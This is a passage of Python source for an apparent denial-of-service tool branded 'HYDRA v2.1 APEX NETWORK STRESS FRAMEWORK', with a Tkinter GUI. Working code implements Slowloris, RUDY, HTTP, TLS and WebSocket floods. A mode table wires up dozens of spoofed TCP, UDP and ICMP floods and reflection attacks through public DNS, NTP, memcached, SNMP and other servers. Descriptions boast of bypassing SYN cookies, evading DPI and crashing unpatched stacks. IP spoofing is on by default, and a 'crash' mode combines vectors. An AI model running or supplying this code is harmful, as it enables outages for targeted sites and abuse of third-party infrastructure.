                    f"Connection: keep-alive\r\n"
                ).encode())
                socks.append(s)
                STATS.record("SLOW", 300)
            except Exception:
                s.close()

    for _ in range(CFG.slowloris_conns):
        if stop.is_set(): break
        _open()

    while not stop.is_set():
        dead = []
        for s in socks:
            try:
                s.send(f"X-Pad: {random.randint(0, 9999999)}\r\n".encode())
                STATS.record("SLOW", 25)
            except Exception:
                dead.append(s)
        for s in dead:
            socks.remove(s)
            try: s.close()
            except Exception: pass
            if not stop.is_set():
                _open()
        time.sleep(10)

    for s in socks:
        try: s.close()
        except Exception: pass


def _rudy(dst, stop: threading.Event):
    port = CFG.port; host = CFG.http_host or dst; path = CFG.http_path; socks = []

    def _open():
        s = tcp_conn(dst, port, CFG.socket_timeout)
        if s:
            try:
                s.send((
                    f"POST {path} HTTP/1.1\r\nHost: {host}\r\n"
                    f"User-Agent: {_rand_ua()}\r\n"
                    f"Content-Length: 10000000\r\n"
                    f"Content-Type: application/x-www-form-urlencoded\r\n"
                    f"Connection: keep-alive\r\n\r\n"
                ).encode())
                socks.append(s)
                STATS.record("RUDY", 300)
            except Exception:
                s.close()

    for _ in range(min(CFG.slowloris_conns, 200)):
        if stop.is_set(): break
        _open()

    while not stop.is_set():
        dead = []
        for s in socks:
            try:
                s.send(b'A')
                STATS.record("RUDY", 1)
            except Exception:
                dead.append(s)
        for s in dead:
            socks.remove(s)
            try: s.close()
            except Exception: pass
            if not stop.is_set():
                _open()
        time.sleep(1)

    for s in socks:
        try: s.close()
        except Exception: pass


def _http_flood(dst, stop: threading.Event):
    port = CFG.port; host = CFG.http_host or dst; path = CFG.http_path
    dl   = (time.monotonic() + CFG.duration) if CFG.duration > 0 else None

    while not stop.is_set():
        if dl and time.monotonic() >= dl:
            stop.set(); break
        s = tcp_conn(dst, port, CFG.socket_timeout)
        if not s:
            STATS.err("HTTP"); continue
        try:
            req = (
                f"{CFG.http_method} {path}?r={random.randint(0, 999999)} HTTP/1.1\r\n"
                f"Host: {host}\r\nUser-Agent: {_rand_ua()}\r\n"
                f"Accept: */*\r\nCache-Control: no-cache\r\n"
                f"Connection: keep-alive\r\n\r\n"
            ).encode()
            s.sendall(req)
            STATS.record("HTTP", len(req))
            s.recv(4096)
        except Exception:
            STATS.err("HTTP")
        finally:
            try: s.close()
            except Exception: pass


def _tls_flood(dst, stop: threading.Event):
    port = CFG.tls_port
    dl   = (time.monotonic() + CFG.duration) if CFG.duration > 0 else None

    while not stop.is_set():
        if dl and time.monotonic() >= dl:
            stop.set(); break
        s = tls_conn(dst, port, CFG.socket_timeout)
        if not s:
            STATS.err("TLS"); continue
        try:
            s.sendall(f"GET / HTTP/1.0\r\nHost: {dst}\r\n\r\n".encode())
            STATS.record("TLS", 50)
            s.recv(1024)
        except Exception:
            STATS.err("TLS")
        finally:
            try: s.close()
            except Exception: pass


def _websocket_flood(dst, stop: threading.Event):
    port = CFG.port; host = CFG.http_host or dst; socks = []
    dl   = (time.monotonic() + CFG.duration) if CFG.duration > 0 else None

    def _open():
        s = tcp_conn(dst, port, CFG.socket_timeout)
        if s:
            try:
                s.sendall(POOL.ws_handshake(host))
                socks.append(s)
                STATS.record("WS", 200)
            except Exception:
                s.close()

    for _ in range(min(CFG.slowloris_conns, 300)):
        if stop.is_set(): break
        _open()

    while not stop.is_set():
        if dl and time.monotonic() >= dl:
            stop.set(); break
        dead = []
        for s in socks:
            try:
                pl   = os.urandom(random.randint(4, 32))
                mask = os.urandom(4)
                masked = bytes(pl[i] ^ mask[i % 4] for i in range(len(pl)))
                frame  = bytes([0x81, 0x80 | len(pl)]) + mask + masked
                s.sendall(frame)
                STATS.record("WS", len(frame))
            except Exception:
                dead.append(s)
        for s in dead:
            socks.remove(s)
            try: s.close()
            except Exception: pass
            if not stop.is_set():
                _open()
        time.sleep(5)

    for s in socks:
        try: s.close()
        except Exception: pass

# ═══════════════════════════════════════════════════════════════════
#  THREAD WRAPPERS
# ═══════════════════════════════════════════════════════════════════

_DNS = ["8.8.8.8", "8.8.4.4", "1.1.1.1", "1.0.0.1",
        "9.9.9.9", "208.67.222.222", "64.6.64.6"]
_NTP = ["129.6.15.28", "129.6.15.29", "132.163.97.1"]

def t_syn(d,s):       _loop("SYN",  lambda: PF.tcp_syn(d, dport(CFG.port)),    d, s)
def t_syn_opts(d,s):  _loop("wSYN", lambda: PF.tcp_syn_opts(d, dport(CFG.port)),d,s)
def t_ack(d,s):       _loop("ACK",  lambda: PF.tcp_ack(d, dport(CFG.port)),    d, s)
def t_ack_data(d,s):  _loop("ACKd", lambda: PF.tcp_ack_data(d, dport(CFG.port)),d,s)
def t_rst(d,s):       _loop("RST",  lambda: PF.tcp_rst(d, dport(CFG.port)),    d, s)
def t_fin(d,s):       _loop("FIN",  lambda: PF.tcp_fin(d, dport(CFG.port)),    d, s)
def t_xmas(d,s):      _loop("XMAS", lambda: PF.tcp_xmas(d, dport(CFG.port)),   d, s)
def t_null(d,s):      _loop("NULL", lambda: PF.tcp_null(d, dport(CFG.port)),   d, s)
def t_ecn(d,s):       _loop("ECN",  lambda: PF.tcp_ecn(d, dport(CFG.port)),    d, s)
def t_urg(d,s):       _loop("URG",  lambda: PF.tcp_urg(d, dport(CFG.port)),    d, s)
def t_mimic(d,s):     _loop("MIM",  lambda: PF.tcp_mimic_http(d, dport(CFG.port)),d,s)
def t_zerowin(d,s):   _loop("0WIN", lambda: PF.tcp_zero_window(d, dport(CFG.port)),d,s)
def t_land(d,s):      _loop("LAND", lambda: PF.tcp_land(d, dport(CFG.port)),   d, s)
def t_frag(d,s):      _loop("fTCP", lambda: PF.tcp_fragmented(d, dport(CFG.port)),d,s)
def t_mixed(d,s):     _loop("mTCP", lambda: PF.tcp_mixed(d, dport(CFG.port)),  d, s)
def t_udp(d,s):       _loop("UDP",  lambda: PF.udp_flood(d, dport(CFG.port)),  d, s)
def t_udp_sweep(d,s): _loop("USWP", lambda: PF.udp_junk_sweep(d, dport(CFG.port)),d,s)
def t_udp_frag(d,s):  _loop("fUDP", lambda: PF.udp_fragmented(d, dport(CFG.port)),d,s)
def t_udp_dns(d,s):   _loop("UDNs", lambda: PF.udp_pseudo_dns(d, 53),          d, s)
def t_udp_ntp(d,s):   _loop("UNTp", lambda: PF.udp_pseudo_ntp(d, 123),         d, s)
def t_udp_quic(d,s):  _loop("QUIC", lambda: PF.udp_quic(d, dport(CFG.port)),   d, s)
def t_icmp_echo(d,s): _loop("ICMP", lambda: PF.icmp_echo(d),                   d, s)
def t_icmp_unr(d,s):  _loop("ICMu", lambda: PF.icmp_unreachable(d),             d, s)
def t_icmp_redir(d,s):_loop("ICMr", lambda: PF.icmp_redirect(d),               d, s)
def t_icmp_ts(d,s):   _loop("ICMt", lambda: PF.icmp_timestamp(d),              d, s)
def t_icmp_big(d,s):  _loop("ICMx", lambda: PF.icmp_oversized(d),              d, s)

def t_amp_dns(d,s):    _amp_loop("aDNS", PF.amp_dns,       d, CFG.dns_resolvers or _DNS, s)
def t_amp_ntp(d,s):    _amp_loop("aNTP", PF.amp_ntp,       d, CFG.ntp_servers or _NTP,  s)
def t_amp_mem(d,s):    _amp_loop("aMC",  PF.amp_memcached, d, CFG.amp_servers or _DNS,  s)
def t_amp_chargen(d,s):_amp_loop("aCHG", PF.amp_chargen,   d, CFG.amp_servers or _DNS,  s)
def t_amp_ssdp(d,s):   _amp_loop("aSSDP",PF.amp_ssdp,      d, CFG.amp_servers or _DNS,  s)
def t_amp_snmp(d,s):   _amp_loop("aSNMP",PF.amp_snmp,      d, CFG.amp_servers or _DNS,  s)
def t_amp_cldap(d,s):  _amp_loop("aCLDP",PF.amp_cldap,     d, CFG.amp_servers or _DNS,  s)
def t_amp_rdp(d,s):    _amp_loop("aRDP", PF.amp_rdp,       d, CFG.amp_servers or _DNS,  s)
def t_slow(d,s):  _slowloris(d, s)
def t_rudy(d,s):  _rudy(d, s)
def t_http(d,s):  _http_flood(d, s)
def t_tls(d,s):   _tls_flood(d, s)
def t_ws(d,s):    _websocket_flood(d, s)

# ═══════════════════════════════════════════════════════════════════
#  MODE MAP
# ═══════════════════════════════════════════════════════════════════

MODES: dict = {
    "syn":     [t_syn],
    "wsyn":    [t_syn_opts],
    "ack":     [t_ack],
    "ackd":    [t_ack_data],
    "rst":     [t_rst],
    "fin":     [t_fin],
    "xmas":    [t_xmas],
    "null":    [t_null],
    "ecn":     [t_ecn],
    "urg":     [t_urg],
    "mimic":   [t_mimic],
    "zerowin": [t_zerowin],
    "land":    [t_land],
    "ftcp":    [t_frag],
    "mtcp":    [t_mixed],
    "udp":     [t_udp],
    "uswp":    [t_udp_sweep],
    "fudp":    [t_udp_frag],
    "udns":    [t_udp_dns],
    "untp":    [t_udp_ntp],
    "quic":    [t_udp_quic],
    "icmp":    [t_icmp_echo],
    "icmu":    [t_icmp_unr],
    "icmr":    [t_icmp_redir],
    "icmt":    [t_icmp_ts],
    "icmx":    [t_icmp_big],
    "adns":    [t_amp_dns],
    "antp":    [t_amp_ntp],
    "amc":     [t_amp_mem],
    "achg":    [t_amp_chargen],
    "assdp":   [t_amp_ssdp],
    "asnmp":   [t_amp_snmp],
    "acldap":  [t_amp_cldap],
    "ardp":    [t_amp_rdp],
    "slow":    [t_slow],
    "rudy":    [t_rudy],
    "http":    [t_http],
    "tls":     [t_tls],
    "ws":      [t_ws],
    # combos
    "tcp":     [t_syn, t_ack, t_rst],
    "both":    [t_syn, t_udp],
    "l3":      [t_syn, t_udp, t_icmp_echo],
    "l7":      [t_slow, t_rudy, t_http],
    "amp":     [t_amp_dns, t_amp_ntp],
    "ampall":  [t_amp_dns, t_amp_ntp, t_amp_mem, t_amp_chargen,
                t_amp_ssdp, t_amp_snmp, t_amp_cldap, t_amp_rdp],
    "mixed":   [t_mixed, t_udp, t_icmp_echo],
    "blitz":   [t_syn, t_syn_opts, t_ack, t_rst, t_udp, t_udp_frag,
                t_icmp_echo, t_amp_dns, t_amp_ntp],
    "all":     [t_syn, t_syn_opts, t_ack, t_ack_data, t_rst, t_fin,
                t_xmas, t_null, t_ecn, t_urg, t_mimic, t_zerowin,
                t_mixed, t_udp, t_udp_sweep, t_udp_frag, t_udp_quic,
                t_icmp_echo, t_icmp_unr, t_icmp_redir, t_amp_dns, t_amp_ntp],
    "max":     [t_syn, t_syn_opts, t_ack, t_ack_data, t_rst, t_fin,
                t_xmas, t_null, t_ecn, t_urg, t_mimic, t_zerowin,
                t_land, t_frag, t_mixed, t_udp, t_udp_sweep, t_udp_frag,
                t_udp_dns, t_udp_ntp, t_udp_quic, t_icmp_echo, t_icmp_unr,
                t_icmp_redir, t_icmp_ts, t_icmp_big, t_amp_dns, t_amp_ntp,
                t_amp_chargen, t_amp_ssdp, t_amp_snmp, t_amp_cldap, t_amp_rdp,
                t_slow, t_rudy, t_http],
}

# ═══════════════════════════════════════════════════════════════════
#  TARGET LOADER
# ═══════════════════════════════════════════════════════════════════

def load_targets(path, cidr_limit=None) -> list:
    """
    FIX: removed hard-coded 128 host cap on CIDR ranges.
    cidr_limit=None means load all; pass an int to cap.
    """
    out = []
    try:
        with open(path) as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                if "/" in line:
                    try:
                        net   = ipaddress.ip_network(line, strict=False)
                        hosts = list(net.hosts())
                        if cidr_limit:
                            hosts = hosts[:cidr_limit]
                        out += [str(h) for h in hosts]
                        continue
                    except ValueError:
                        pass
                try:
                    ipaddress.ip_address(line)
                    out.append(line)
                except ValueError:
                    try:
                        resolved = socket.gethostbyname(line)
                        out.append(resolved)
                        LOG.info(f"resolved {line} → {resolved}")
                    except socket.gaierror:
                        LOG.warning(f"could not resolve: {line}")
    except FileNotFoundError:
        LOG.error(f"{path} not found")
    return out

# ═══════════════════════════════════════════════════════════════════
#  STATS PRINTER THREAD (CLI mode)
# ═══════════════════════════════════════════════════════════════════

def _stats_thread(stop: threading.Event):
    while not stop.is_set():
        time.sleep(CFG.stats_interval)
        STATS.tick()
        print(STATS.report(), end="", flush=True)
        if CFG.output_json:
            try:
                with open(CFG.output_json, "w") as f:
                    json.dump(STATS.to_dict(), f, indent=2)
            except Exception:
                pass

# ═══════════════════════════════════════════════════════════════════
#  BANNER
# ═══════════════════════════════════════════════════════════════════

BANNER = """
\033[91m╔══════════════════════════════════════════════════════════════════╗
║  ██╗  ██╗██╗   ██╗██████╗ ██████╗  █████╗     ██╗   ██╗██████╗  ║
║  ██║  ██║╚██╗ ██╔╝██╔══██╗██╔══██╗██╔══██╗    ██║   ██║╚════██╗ ║
║  ███████║ ╚████╔╝ ██║  ██║██████╔╝███████║    ██║   ██║ █████╔╝ ║
║  ██╔══██║  ╚██╔╝  ██║  ██║██╔══██╗██╔══██║    ╚██╗ ██╔╝██╔═══╝  ║
║  ██║  ██║   ██║   ██████╔╝██║  ██║██║  ██║     ╚████╔╝ ███████╗ ║
║  ╚═╝  ╚═╝   ╚═╝   ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝     ╚═══╝  ╚══════╝ ║
║  APEX NETWORK STRESS FRAMEWORK v2.1  +  GUI                      ║
╚══════════════════════════════════════════════════════════════════╝\033[0m
"""

# ═══════════════════════════════════════════════════════════════════════════════
#  GUI
# ═══════════════════════════════════════════════════════════════════════════════

BG        = "#0d0d0d"; BG2 = "#141414"; BG3 = "#1a1a1a"; BORDER = "#2a2a2a"
ORANGE    = "#e87c1e"; RED = "#c0392b"; RED_BRIGHT = "#e74c3c"
GREEN     = "#27ae60"; GREEN_BRIGHT = "#2ecc71"; WHITE = "#e8e8e8"
GREY      = "#666666"; CYAN = "#1abc9c"; YELLOW = "#f39c12"
PURPLE    = "#9b59b6"; BLUE = "#3498db"; PINK = "#e91e8c"

TCP_MODES   = ["syn","wsyn","ack","ackd","rst","fin","xmas","null","ecn","urg","mimic","zerowin","land","ftcp","mtcp"]
UDP_MODES   = ["udp","uswp","fudp","udns","untp","quic"]
ICMP_MODES  = ["icmp","icmu","icmr","icmt","icmx"]
AMP_MODES   = ["adns","antp","amc","achg","assdp","asnmp","acldap","ardp"]
L7_MODES    = ["slow","rudy","http","tls","ws"]
COMBO_MODES = ["tcp","both","l3","l7","amp","ampall","mixed","blitz","all","max"]

MODE_COLORS = {
    "syn":RED_BRIGHT,"wsyn":RED_BRIGHT,"ack":RED_BRIGHT,"ackd":RED_BRIGHT,
    "rst":RED_BRIGHT,"fin":RED_BRIGHT,"xmas":RED_BRIGHT,"null":RED_BRIGHT,
    "ecn":RED_BRIGHT,"urg":RED_BRIGHT,"mimic":RED_BRIGHT,"zerowin":RED_BRIGHT,
    "land":RED_BRIGHT,"ftcp":RED_BRIGHT,"mtcp":RED_BRIGHT,
    "udp":BLUE,"uswp":BLUE,"fudp":BLUE,"udns":BLUE,"untp":BLUE,"quic":BLUE,
    "icmp":CYAN,"icmu":CYAN,"icmr":CYAN,"icmt":CYAN,"icmx":CYAN,
    "adns":YELLOW,"antp":YELLOW,"amc":YELLOW,"achg":YELLOW,
    "assdp":YELLOW,"asnmp":YELLOW,"acldap":YELLOW,"ardp":YELLOW,
    "slow":PURPLE,"rudy":PURPLE,"http":PURPLE,"tls":PURPLE,"ws":PURPLE,
    "tcp":ORANGE,"both":ORANGE,"l3":ORANGE,"l7":ORANGE,"amp":ORANGE,"ampall":ORANGE,
    "mixed":ORANGE,"blitz":PINK,"all":PINK,"max":PINK,
}

MODE_DESC = {
    "syn":     "TCP SYN flood — exhausts half-open connection table",
    "wsyn":    "SYN + MSS/SACK/TS options — bypasses SYN cookies",
    "ack":     "ACK flood — wastes CPU on stateless ACK processing",
    "ackd":    "ACK+PSH with payload — mimics real session data",
    "rst":     "RST flood — tears down established connections",
    "fin":     "FIN+ACK flood",
    "xmas":    "XMAS (FIN+PSH+URG) — crashes unpatched stacks",
    "null":    "NULL flood — zero flags",
    "ecn":     "ECN confusion — hits ECN-unaware middleboxes",
    "urg":     "URG pointer flood",
    "mimic":   "HTTP-mimic SYN — tricks L4 filters",
    "zerowin": "Zero-window SYN — forces target probing loop",
    "land":    "LAND attack — src==dst, same port",
    "ftcp":    "Fragmented TCP — evades stateless DPI",
    "mtcp":    "Random mixed TCP flags",
    "udp":     "UDP flood",
    "uswp":    "UDP port sweep — saturates conntrack",
    "fudp":    "Fragmented UDP",
    "udns":    "UDP pseudo-DNS",
    "untp":    "UDP pseudo-NTP",
    "quic":    "QUIC initial flood",
    "icmp":    "ICMP echo flood",
    "icmu":    "ICMP unreachable",
    "icmr":    "ICMP redirect — poisons routing",
    "icmt":    "ICMP timestamp",
    "icmx":    "Oversized ICMP (Ping of Death variant)",
    "adns":    "DNS amplification (up to 70×)",
    "antp":    "NTP MON_GETLIST (556× amp)",
    "amc":     "Memcached amp (51,000×)",
    "achg":    "CHARGEN amplification",
    "assdp":   "SSDP amp",
    "asnmp":   "SNMP GetBulk (650× amp)",
    "acldap":  "CLDAP/LDAP amp (55×)",
    "ardp":    "RDP amplification",
    "slow":    "Slowloris — holds HTTP connections open",
    "rudy":    "RUDY — slow POST body, holds server threads",
    "http":    "HTTP flood",
    "tls":     "TLS handshake flood — CPU-intensive",
    "ws":      "WebSocket connection flood",
    "tcp":     "SYN+ACK+RST combo",
    "both":    "SYN+UDP combo",
    "l3":      "SYN+UDP+ICMP",
    "l7":      "Slow+RUDY+HTTP",
    "amp":     "DNS+NTP amp",
    "ampall":  "All 8 amplification vectors",
    "mixed":   "Mixed+UDP+ICMP",
    "blitz":   "9 mixed vectors",
    "all":     "22 vectors — heavy",
    "max":     "ALL 36 vectors — APEX MAXIMUM",
}

# shared stop event for GUI sessions
_gui_stop = threading.Event()
_gui_log_q: queue.Queue = queue.Queue()
_gui_session_thread: Optional[threading.Thread] = None


def _gui_run_session(ip, port, threads_n, rate, duration, payload_size, mode,
                     spoof, rand_ttl_, rand_port_, fragment_, burst, burst_iv,
                     http_host, http_path, tls_port, sl_conns,
                     amp_srv, dns_res, ntp_srv, crash,
                     on_tick, on_done, on_crash):
    """Runs hydra2 engine in-process, calls GUI callbacks on each tick."""
    global CFG, STATS

    STATS = Stats()

    CFG.port            = port
    CFG.rate            = rate
    CFG.threads         = threads_n
    CFG.payload_size    = payload_size
    CFG.duration        = duration
    CFG.burst           = burst
    CFG.burst_interval  = burst_iv
    CFG.spoof_src       = spoof
    CFG.randomize_ttl   = rand_ttl_
    CFG.randomize_port  = rand_port_
    CFG.fragment        = fragment_
    CFG.http_host       = http_host
    CFG.http_path       = http_path
    CFG.tls_port        = tls_port
    CFG.slowloris_conns = sl_conns
    CFG.amp_servers     = [s.strip() for s in amp_srv.split(",") if s.strip()]
    CFG.dns_resolvers   = [s.strip() for s in dns_res.split(",") if s.strip()]
    CFG.ntp_servers     = [s.strip() for s in ntp_srv.split(",") if s.strip()]

    if crash:
        funcs          = MODES.get("blitz", MODES["both"])
        actual_threads = max(threads_n * 2, 16)
    else:
        funcs          = MODES.get(mode, MODES["both"])
        actual_threads = threads_n

    vectors = len(funcs)
    targets = [ip]

    # FIX: use a local stop event that GUI's global _gui_stop feeds into
    local_stop = threading.Event()

    def _watch_global():
        while not local_stop.is_set():
            if _gui_stop.is_set():
                local_stop.set()
            time.sleep(0.1)

    threading.Thread(target=_watch_global, daemon=True).start()

    t0 = time.monotonic()
    dl = (t0 + duration) if duration > 0 else None
    total_workers = actual_threads * len(targets) * vectors

    with ThreadPoolExecutor(max_workers=total_workers + 2) as pool:
        for tgt in targets:
            for fn in funcs:
                for _ in range(actual_threads):
                    if local_stop.is_set(): break
                    pool.submit(fn, tgt, local_stop)

        pp = pb = 0; pt = t0
        while not local_stop.is_set():
            time.sleep(1.0)
            now = time.monotonic(); el = now - t0; dt = max(now - pt, 0.001)
            STATS.tick()
            with STATS._lock:
                tot_sent  = sum(STATS.sent.values())
                tot_bytes = sum(STATS.bytes_tx.values())
                tot_drops = sum(STATS.errors.values())
            pps  = (tot_sent  - pp) / dt
            mbps = ((tot_bytes - pb) * 8 / dt) / 1e6
            on_tick(el, tot_sent, tot_drops, pps, mbps, STATS.peak_pps)
            pp = tot_sent; pb = tot_bytes; pt = now
            if dl and now >= dl:
                local_stop.set()
                if crash:
                    on_crash(el, tot_sent, tot_bytes)
                break

        local_stop.set()

    on_done()


class HydraApp:
    def __init__(self, root: tk.Tk):
        self.root = root
        root.title("HYDRA v2.1 — APEX STRESS FRAMEWORK")
        root.configure(bg=BG)
        root.geometry("1120x860")
        root.minsize(900, 720)

        self.fb  = tkfont.Font(family="Consolas", size=8)
        self.fm  = tkfont.Font(family="Consolas", size=9)
        self.fm2 = tkfont.Font(family="Consolas", size=10)
        self.fl  = tkfont.Font(family="Consolas", size=8)
        self.fs2 = tkfont.Font(family="Consolas", size=13, weight="bold")
        self.ft  = tkfont.Font(family="Consolas", size=18, weight="bold")
        self.fsc = tkfont.Font(family="Consolas", size=8)

        self.running    = False
        self.crash_mode = False
        self._dur       = 0
        self._t0        = 0.0
        self._sel_mode  = "both"
        self._pulse_p   = False
        self._prog_id   = None   # FIX: track after-id to cancel

        self._build_header()
        self._build_stats_bar()
        self._build_main()
        self._build_progress()
        self._build_buttons()
        self._build_log()

        self._pulse()
        self._poll()

        self._ll("HYDRA v2.1 — APEX NETWORK STRESS FRAMEWORK", "h")
        self._ll("root/admin required for raw socket modes (all L3/ICMP/AMP vectors).", "o")
        self._ll("L7 modes (slow/rudy/http/tls/ws) work without root.", "c")
        self._ll("─"*80, "gr")

    # ── HEADER ────────────────────────────────────────────────────────────────
    def _build_header(self):
        hf = tk.Frame(self.root, bg=BG)
        hf.pack(fill="x")
        tk.Label(hf, text="HYDRA ", bg=BG, fg=RED_BRIGHT, font=self.ft).pack(side="left", padx=14, pady=6)
        tk.Label(hf, text="v2.1", bg=BG, fg=WHITE, font=self.ft).pack(side="left", pady=6)
        tk.Label(hf, text="APEX NETWORK STRESS FRAMEWORK",
                 bg=BG, fg=GREY, font=self.fl).pack(side="left", padx=10)
        self._status_lbl = tk.Label(hf, text="● IDLE", bg=BG, fg=GREY, font=self.fm)
        self._status_lbl.pack(side="right", padx=16)
        tk.Frame(self.root, bg=BORDER, height=1).pack(fill="x")

    # ── STATS BAR ─────────────────────────────────────────────────────────────
    def _build_stats_bar(self):
        sf = tk.Frame(self.root, bg=BG2)
        sf.pack(fill="x")
        for i in range(6):
            sf.columnconfigure(i, weight=1)

        def cell(col, label, init, color=WHITE):
            if col > 0:
                tk.Frame(sf, bg=BORDER, width=1).grid(row=0, column=col, sticky="ns")
            f = tk.Frame(sf, bg=BG2, padx=10, pady=6)
            f.grid(row=0, column=col, sticky="nsew")
            tk.Label(f, text=label, bg=BG2, fg=GREY, font=self.fl).pack(anchor="w")
            v = tk.Label(f, text=init, bg=BG2, fg=color, font=self.fs2)
            v.pack(anchor="w")
            return v

        self._s_sent    = cell(0, "SENT",       "0",           CYAN)
        self._s_drops   = cell(1, "DROPS",      "0",           RED_BRIGHT)
        self._s_pps     = cell(2, "PPS",        "0",           GREEN_BRIGHT)
        self._s_mbps    = cell(3, "THROUGHPUT", "0.000 Mbps",  ORANGE)
        self._s_elapsed = cell(4, "ELAPSED",    "0.0s",        YELLOW)
        self._s_status  = cell(5, "STATUS",     "IDLE",        GREY)
        tk.Frame(self.root, bg=BORDER, height=1).pack(fill="x")

    # ── MAIN BODY ─────────────────────────────────────────────────────────────
    def _build_main(self):
        body = tk.Frame(self.root, bg=BG)
        body.pack(fill="x")
        body.columnconfigure(0, weight=0)
        body.columnconfigure(1, weight=1)
        self._build_config(body)
        self._build_modes(body)

    def _entry_row(self, parent, row, label, default, w=10):
        tk.Label(parent, text=label, bg=BG2, fg=GREY, font=self.fl,
                 anchor="w").grid(row=row, column=0, sticky="w", padx=(10,4), pady=2)
        v = tk.StringVar(value=str(default))
        tk.Entry(parent, textvariable=v, bg=BG3, fg=WHITE,
                 insertbackground=WHITE, relief="flat", bd=0, font=self.fm2, width=w,
                 highlightthickness=1, highlightcolor=BORDER,
                 highlightbackground=BORDER
                 ).grid(row=row, column=1, sticky="ew", padx=(0,10), pady=2, ipady=2)
        return v

    def _chk_row(self, parent, row, label, default=True):
        v = tk.BooleanVar(value=default)
        tk.Checkbutton(parent, text=label, variable=v, bg=BG2, fg=WHITE,
                       selectcolor=BG3, activebackground=BG2,
                       activeforeground=CYAN, font=self.fl
                       ).grid(row=row, column=0, columnspan=2,
                              sticky="w", padx=10, pady=1)
        return v

    def _build_config(self, parent):
        lf = tk.Frame(parent, bg=BG2)
        lf.grid(row=0, column=0, sticky="nsew")
        lf.columnconfigure(1, weight=1)

        tk.Label(lf, text=" TARGET AND SETTINGS", bg=BG2, fg=ORANGE,
                 font=self.fsc).grid(row=0, column=0, columnspan=2,
                                     sticky="w", padx=10, pady=(6,4))

        self.v_ip      = self._entry_row(lf, 1,  "TARGET IP",        "", 20)
        self.v_port    = self._entry_row(lf, 2,  "PORT",             "80")
        self.v_threads = self._entry_row(lf, 3,  "THREADS",          "32")
        self.v_rate    = self._entry_row(lf, 4,  "RATE (pps/thread)","100000", 12)
        self.v_dur     = self._entry_row(lf, 5,  "DURATION (s, 0=∞)","0")
        self.v_size    = self._entry_row(lf, 6,  "PAYLOAD SIZE",     "1024")
        self.v_burst   = self._entry_row(lf, 7,  "BURST (0=off)",    "0")
        self.v_bursti  = self._entry_row(lf, 8,  "BURST INTERVAL",   "0.5")
        self.v_prange  = self._entry_row(lf, 9,  "PORT RANGE",       "1-65535", 14)
        self.v_hhost   = self._entry_row(lf, 10, "HTTP HOST",        "", 14)
        self.v_hpath   = self._entry_row(lf, 11, "HTTP PATH",        "/", 14)
        self.v_tlsp    = self._entry_row(lf, 12, "TLS PORT",         "443")
        self.v_slconns = self._entry_row(lf, 13, "SLOWLORIS CONNS",  "500")
        self.v_ampsrv  = self._entry_row(lf, 14, "AMP SERVERS",      "", 14)
        self.v_dnsres  = self._entry_row(lf, 15, "DNS RESOLVERS",    "", 14)
        self.v_ntpsrv  = self._entry_row(lf, 16, "NTP SERVERS",      "", 14)

        tk.Frame(lf, bg=BORDER, height=1).grid(row=17, column=0, columnspan=2,
                                                sticky="ew", padx=8, pady=3)
        self.v_spoof   = self._chk_row(lf, 18, "IP SPOOFING",   True)
        self.v_rttl    = self._chk_row(lf, 19, "RAND TTL",      True)
        self.v_rport   = self._chk_row(lf, 20, "RAND DST PORT", True)
        self.v_frag    = self._chk_row(lf, 21, "FRAGMENT",      False)
        self.v_verbose = self._chk_row(lf, 22, "VERBOSE",       False)

    def _build_modes(self, parent):
        rf = tk.Frame(parent, bg=BG, bd=0)
        rf.grid(row=0, column=1, sticky="nsew")

        tk.Label(rf, text=" SELECT ATTACK MODE", bg=BG, fg=ORANGE,
                 font=self.fsc).pack(fill="x", padx=10, pady=(6,0))

        self._desc_lbl = tk.Label(rf, text=MODE_DESC.get("both",""),
                                  bg=BG, fg=CYAN, font=self.fl,
                                  wraplength=460, justify="left", anchor="w")
        self._desc_lbl.pack(fill="x", padx=10, pady=(0,4))

        self._mode_var  = tk.StringVar(value="both")
        self._mode_btns = {}

        def section(title, modes, color):
            tk.Label(rf, text=f"  {title}", bg=BG, fg=color,
                     font=self.fl, anchor="w").pack(fill="x", padx=8, pady=(3,0))
            row_f = tk.Frame(rf, bg=BG)
            row_f.pack(fill="x", padx=6)
            for i, m in enumerate(modes):
                mc = MODE_COLORS.get(m, WHITE)
                b  = tk.Radiobutton(
                    row_f, text=m.upper(), variable=self._mode_var, value=m,
                    bg=BG, fg=GREY, selectcolor="#2a0a0a",
                    activebackground=BG, activeforeground=mc,
                    indicatoron=False, relief="groove", bd=1,
                    padx=5, pady=3, font=self.fl, width=7,
                    highlightthickness=0,
                    command=lambda mv=m: self._on_mode(mv)
                )
                b.grid(row=i//8, column=i%8, padx=1, pady=1, sticky="ew")
                self._mode_btns[m] = (b, mc)
            tk.Frame(rf, bg=BORDER, height=1).pack(fill="x", padx=8, pady=1)

        section("── TCP ──────────────────────────────────────────────", TCP_MODES,  RED_BRIGHT)
        section("── UDP ──────────────────────────────────────────────", UDP_MODES,  BLUE)
        section("── ICMP ─────────────────────────────────────────────", ICMP_MODES, CYAN)
        section("── AMP ──────────────────────────────────────────────", AMP_MODES,  YELLOW)
        section("── L7 ───────────────────────────────────────────────", L7_MODES,   PURPLE)
        section("── COMBO ────────────────────────────────────────────", COMBO_MODES, PINK)

        self._on_mode("both")

    def _on_mode(self, m):
        self._mode_var.set(m); self._sel_mode = m
        col  = MODE_COLORS.get(m, WHITE)
        desc = MODE_DESC.get(m, "")
        self._desc_lbl.config(text=desc, fg=col)
        self._s_status.config(text=m.upper(), fg=col)
        for k, (b, c) in self._mode_btns.items():
            if k == m:
                b.config(fg=c, bg="#1a0a0a", relief="sunken")
            else:
                b.config(fg=GREY, bg=BG, relief="groove")

    # ── PROGRESS BAR ──────────────────────────────────────────────────────────
    def _build_progress(self):
        pf = tk.Frame(self.root, bg=BG, height=5)
        pf.pack(fill="x")
        self.pb = tk.Frame(pf, bg=GREEN, height=5)
        self.pb.place(relx=0, rely=0, relwidth=0, relheight=1)

    # ── BUTTONS ───────────────────────────────────────────────────────────────
    def _build_buttons(self):
        tk.Frame(self.root, bg=BORDER, height=1).pack(fill="x")
        br = tk.Frame(self.root, bg=BG, pady=8, padx=18)
        br.pack(fill="x")

        btn = dict(font=self.fm, relief="flat", bd=0, padx=22, pady=9, cursor="hand2")

        self.bst = tk.Button(br, text="▶  START", bg=GREEN, fg=WHITE,
                             activebackground=GREEN_BRIGHT, activeforeground=WHITE,
                             command=self._start, **btn)
        self.bst.pack(side="left", padx=(0,6))

        self.bsp = tk.Button(br, text="■  STOP", bg="#5a1a1a", fg="#888",
                             activebackground=RED, activeforeground=WHITE,
